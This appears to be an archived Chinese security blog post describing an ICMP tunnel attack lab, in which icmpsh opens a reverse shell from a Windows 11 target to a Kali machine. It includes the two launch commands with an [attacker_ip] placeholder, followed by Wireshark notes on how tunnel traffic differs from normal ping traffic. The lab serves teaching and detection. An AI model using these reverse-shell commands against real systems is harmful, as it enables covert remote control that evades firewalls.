---
title: ICMP隧道攻击
author: M4nd3l3y3v
blog_name: 第647号宇宙の研究所
blog_url: https://mandeleyev.github.io/
source_url: https://mandeleyev.github.io/2025/05/04/ICMP%E9%9A%A7%E9%81%93%E6%94%BB%E5%87%BB
published_at: '2025-05-03'
archived_at: '2027-01-01'
category: 13-network-system
tags:
- Security
summary: ICMP隧道攻击关于ICMP协议1.ICMP协议的全称是互联网控制消息协议，基于IP协议发送控制消息，控制消息指的就是网络通不通，主机是否可达，路由是否可用 2.ICMP主要应用在各种网络诊断工具中，最主要的就是ping。ping可以知道对面的主机是否与自己联通
  3.ICMP包可以携带少量的数据，一般来说icmp请求包...
license: 版权归原作者所有
content_hash: sha256:68f89ee0a436f422761b9a6803bb68f0cff1ab28f75b38af64ceb4e6767d0838
---

> **原文标题**：ICMP隧道攻击
> **作者 / 博客**：M4nd3l3y3v（[第647号宇宙の研究所](https://mandeleyev.github.io/)）
> **原文链接**：<https://mandeleyev.github.io/2025/05/04/ICMP%E9%9A%A7%E9%81%93%E6%94%BB%E5%87%BB>
> **发布日期**：2025-05-03 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 关于ICMP协议

1.ICMP协议的全称是互联网控制消息协议，基于IP协议发送控制消息，控制消息指的就是网络通不通，主机是否可达，路由是否可用

2.ICMP主要应用在各种网络诊断工具中，最主要的就是ping。ping可以知道对面的主机是否与自己联通

3.ICMP包可以携带少量的数据，一般来说icmp请求包和返回包的Data部分都是一样的

## 关于ICMP隧道攻击

由于ICMP流量会被防火墙忽略或者不完全检测，所以攻击者利用其隐蔽性，可以搭建一条ICMP隧道对靶机实现控制。缺点是不太稳定

## 实验

目标：用icmpsh实现反弹shell，实现攻击机对靶机的控制，同时记录并分析正常的icmp流量和icmp隧道流量的不同

攻击机：Kal-Linux-2024.1；靶机：Windows 11，两者处于同一虚拟网络中

注意icmpsh需要clone依赖项Impacket并且安装。（clone+setup.py）

在安装目录下：

```
sudo python2 ./icmpsh_m.py [attacker_ip] [target_ip]
```

在靶机上：

把安装目录的icmpsh.exe复制到某个目录下，打开cmd

```
icmpsh.exe -t [attacker_ip]
```

这样一来就成功的反弹shell了

![0](./images/01.webp)

用wireshark抓取流量发现如下特征：

1.ICMP包数量较大

![1](./images/02.webp)

2.request和reply的Data部分是不同的

这个是隧道部分流量的request和reply（注意我是在靶机上监控的流量，所以攻击机反而成了reply）

reply

![2](./images/03.webp)

request

![3](./images/04.webp)

正常部分的reply和request的Data部分均为

![4](./images/05.png)

3.Data部分和正常的icmp包有所区别

前者的Data长度在实验中是64，后者是40，差异还是很明显的
